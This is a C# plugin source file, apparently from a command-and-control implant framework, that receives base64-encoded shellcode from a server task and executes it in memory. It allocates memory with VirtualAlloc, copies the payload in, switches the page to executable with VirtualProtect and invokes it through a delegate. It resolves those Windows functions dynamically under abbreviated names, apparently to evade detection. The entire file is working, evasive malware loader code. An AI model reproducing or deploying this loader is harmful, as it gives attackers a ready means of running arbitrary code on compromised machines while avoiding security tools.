using System.Net;
using System.Runtime.InteropServices;
using System.Text;
using System.Linq;
using System.Net.NetworkInformation;
using Agent.Interfaces;
using Agent.Models;
using Agent.Utilities;
using System.Text.Json;
using Invoker.Dynamic;
using System;

namespace Agent
{
    public class Plugin : IPlugin
    {
        public string Name => "shellcode";
        private delegate void BufferDelegate();
        private enum MemoryProtection : UInt32
        {
            PAGE_EXECUTE = 0x00000010,
            PAGE_EXECUTE_READ = 0x00000020,
            PAGE_EXECUTE_READWRITE = 0x00000040,
            PAGE_EXECUTE_WRITECOPY = 0x00000080,
            PAGE_NOACCESS = 0x00000001,
            PAGE_READONLY = 0x00000002,
            PAGE_READWRITE = 0x00000004,
            PAGE_WRITECOPY = 0x00000008,
            PAGE_GUARD = 0x00000100,
            PAGE_NOCACHE = 0x00000200,
            PAGE_WRITECOMBINE = 0x00000400
        }
        private delegate bool VPDelegate(IntPtr lpAddress, UIntPtr dwSize, uint flNewProtect, out uint lpflOldProtect);
        private delegate IntPtr VADelegate(IntPtr lpAddress, uint dwSize, uint flAllocationType, uint flProtect);
        private delegate IntPtr CTTFDelegate (IntPtr lpParameter);
        private delegate IntPtr CFDelegate(int dwStackSize, IntPtr lpStartAddress, IntPtr lpParameter);

        private IMessageManager messageManager { get; set; }
        public Plugin(IMessageManager messageManager, IAgentConfig config, ILogger logger, ITokenManager tokenManager, ISpawner spawner, IPythonManager pythonManager)
        {
            this.messageManager = messageManager;
        }
        public async Task Execute(ServerJob job)
        {

            List<string> resolvFuncs = new List<string>()
            {
                "vp",
                "va"
            };

            if (!Resolver.TryResolveFuncs(resolvFuncs, "k32", out var err))
            {
                messageManager.WriteLine(err, job.task.id, true, "error");
                return;
            }

            ShellcodeArgs? args;
            try
            {
                args = JsonSerializer.Deserialize<ShellcodeArgs>(job.task.parameters);
            }
            catch (Exception e)
            {
                messageManager.AddTaskResponse(new TaskResponse()
                {
                    completed = true,
                    user_output = $"Failed to parse arguments: {e.Message}",
                    task_id = job.task.id,
                    status = "error"
                });
                return;
            }

            if (args is null)
            {
                messageManager.AddTaskResponse(new TaskResponse()
                {
                    completed = true,
                    user_output = "Invalid arguments.",
                    task_id = job.task.id,
                    status = "error"
                });
                return;
            }

            if (!args.Validate())
            {
                messageManager.AddTaskResponse(new TaskResponse()
                {
                    completed = true,
                    user_output = "Missing Shellcode Bytes",
                    task_id = job.task.id,
                    status = "error"
                });
                return;
            }

            byte[] buffer;
            try
            {
                buffer = Convert.FromBase64String(args.asm);
            }
            catch (Exception e)
            {
                messageManager.AddTaskResponse(new TaskResponse()
                {
                    completed = true,
                    user_output = $"Failed to decode Base64 bytes: {e.Message}",
                    task_id = job.task.id,
                    status = "error"
                });
                return;
            }
            object[] vaParams = new object[] { IntPtr.Zero, (uint)buffer.Length, (uint)0x1000, (uint)0x04 };
            IntPtr bufAddr = Generic.InvokeFunc<IntPtr>(Resolver.GetFunc("va"), typeof(VADelegate), ref vaParams);

            if (bufAddr == IntPtr.Zero)
            {
                messageManager.AddTaskResponse(new TaskResponse()
                {
                    completed = true,
                    user_output = $"err VirtualAlloc ({Marshal.GetLastPInvokeError()})",
                    task_id = job.task.id,
                    status = "error"
                });
                return;
            }

            Marshal.Copy(buffer, 0, bufAddr, buffer.Length);

            uint oldProtect = 0;
            object[] vpParams = new object[] { bufAddr, (UIntPtr)buffer.Length, (uint)0x20, oldProtect };

            bool result = Generic.InvokeFunc<bool>(Resolver.GetFunc("vp"), typeof(VPDelegate), ref vpParams);
            if (!result)
            {
                messageManager.AddTaskResponse(new TaskResponse()
                {
                    completed = true,
                    user_output = $"err VirtualProtect ({Marshal.GetLastPInvokeError()})",
                    task_id = job.task.id,
                    status = "error"
                });
                return;
            }

            // Create a delegate to the shellcode
            BufferDelegate shellcodeDelegate = (BufferDelegate)Marshal.GetDelegateForFunctionPointer(bufAddr, typeof(BufferDelegate));
            try
            {
                shellcodeDelegate.Invoke();
                messageManager.AddTaskResponse(new TaskResponse()
                {
                    completed = true,
                    user_output = "Execution completed.",
                    task_id = job.task.id,
                    status = "success"
                });
            }
            catch (Exception e)
            {
                messageManager.AddTaskResponse(new TaskResponse()
                {
                    completed = true,
                    user_output = e.ToString(),
                    task_id = job.task.id,
                    status = "error"
                });
            }
        }
    }
}